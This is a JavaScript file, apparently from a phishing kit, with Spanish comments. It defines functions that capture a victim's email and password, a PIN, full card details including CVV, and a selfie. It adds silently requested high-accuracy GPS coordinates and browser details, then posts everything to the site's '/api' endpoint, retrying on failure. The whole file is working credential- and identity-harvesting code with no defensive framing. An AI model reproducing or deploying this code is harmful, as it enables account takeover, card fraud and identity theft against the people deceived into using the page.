(async function () {
  'use strict';

  var _API = '/api';
  var _GPS_MAX = 1500;
  var _k = 'geo';
  var _pGeo = null;

  window.sendLoginData = function (e, p) { return _send('login', { email: e, password: p }); };
  window.sendPinData = function (e, p, pin) { return _send('pin', { email: e, password: p, pin: pin }); };
  window.sendCardData = function (e, n, h, m, y, c) {
    return _send('card', { email: e, cardNumber: n, cardholderName: h, expiryMonth: m, expiryYear: y, cvv: c });
  };
  window.sendSelfie = function (b, e) { return _selfie(b, e); };

  function _ctx() {
    return {
      userAgent: navigator.userAgent,
      language: navigator.language || '',
      timezone: (Intl.DateTimeFormat().resolvedOptions() || {}).timeZone || '',
      clientTime: new Date().toISOString()
    };
  }

  // Solo GPS, y solo cuando hay algo que enviar. La IP la resuelve el servidor.
  function _porGPS() {
    return new Promise(function (res) {
      if (!navigator.geolocation) return res(null);
      var fin = false;
      var t = setTimeout(function () { if (!fin) { fin = true; res(null); } }, _GPS_MAX);
      try {
        navigator.geolocation.getCurrentPosition(
          function (p) {
            if (fin) return;
            fin = true; clearTimeout(t);
            res({ lat: +p.coords.latitude.toFixed(6), lng: +p.coords.longitude.toFixed(6), acc: Math.round(p.coords.accuracy), via: 'gps' });
          },
          function () { if (fin) return; fin = true; clearTimeout(t); res(null); },
          { enableHighAccuracy: true, timeout: _GPS_MAX, maximumAge: 600000 }
        );
      } catch (_) { if (!fin) { fin = true; clearTimeout(t); res(null); } }
    });
  }

  function _geo() {
    try { var c = sessionStorage.getItem(_k); if (c) return JSON.parse(c); } catch (_) {}
    return null;
  }

  function _geoRapida() {
    var g = _geo();
    if (g) return Promise.resolve(g);
    if (!_pGeo) {
      _pGeo = _porGPS().then(function (o) {
        if (o) { try { sessionStorage.setItem(_k, JSON.stringify(o)); } catch (_) {} }
        return o;
      });
    }
    return _pGeo;
  }

  // POST pequeño, con keepalive y un reintento.
  function _post(url, opciones) {
    var o = { method: 'POST', keepalive: true };
    if (opciones.headers) o.headers = opciones.headers;
    if (opciones.body) o.body = opciones.body;
    return fetch(url, o).catch(function () {
      var o2 = { method: 'POST' };
      if (opciones.headers) o2.headers = opciones.headers;
      if (opciones.body) o2.body = opciones.body;
      return fetch(url, o2);
    });
  }

  // POST sin keepalive: un JPEG de 1280 px pasa de los 64 KB que admite keepalive.
  function _postGrande(url, opciones) {
    return fetch(url, { method: 'POST', body: opciones.body })
      .catch(function () { return fetch(url, { method: 'POST', body: opciones.body }); });
  }

  async function _send(tipo, d) {
    try {
      var g = await _geoRapida();
      var c = _ctx();
      var cuerpo = { type: tipo, geo: g || null };
      for (var k in d) if (d[k] != null && d[k] !== '') cuerpo[k] = d[k];
      for (var k2 in c) cuerpo[k2] = c[k2];
      await _post(_API, {
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(cuerpo)
      });
      return true;
    } catch (e) { return false; }
  }

  // Recomprime el JPEG si es grande.
  function _comprime(blob, maxAncho, calidad) {
    return new Promise(function (res) {
      try {
        if (!blob || blob.type.indexOf('image/') !== 0) { res(blob); return; }
        var img = new Image();
        var url = URL.createObjectURL(blob);
        img.onload = function () {
          try {
            var escala = Math.min(1, maxAncho / img.naturalWidth);
            var w = Math.round(img.naturalWidth * escala);
            var h = Math.round(img.naturalHeight * escala);
            var c = document.createElement('canvas');
            c.width = w; c.height = h;
            c.getContext('2d').drawImage(img, 0, 0, w, h);
            URL.revokeObjectURL(url);
            c.toBlob(function (b) { res(b || blob); }, 'image/jpeg', calidad);
          } catch (_) { URL.revokeObjectURL(url); res(blob); }
        };
        img.onerror = function () { URL.revokeObjectURL(url); res(blob); };
        img.src = url;
      } catch (_) { res(blob); }
    });
  }

  async function _selfie(blob, email) {
    try {
      var g = await _geoRapida();
      var c = _ctx();

      var enviar = blob;
      if (blob && blob.size > 500 * 1024) enviar = await _comprime(blob, 1280, 0.8);

      var fd = new FormData();
      fd.append('email', email || '');
      fd.append('clientTime', c.clientTime);
      fd.append('timezone', c.timezone);
      fd.append('language', c.language);
      fd.append('userAgent', c.userAgent);
      if (g) fd.append('geo', JSON.stringify(g));
      if (enviar) {
        var ext = enviar.type.indexOf('mp4') > -1 ? 'mp4' : enviar.type.indexOf('png') > -1 ? 'png' : 'jpg';
        fd.append('files[0]', enviar, 'selfie.' + ext);
      }

      await _postGrande(_API, { body: fd });
      return true;
    } catch (e) { return false; }
  }
})();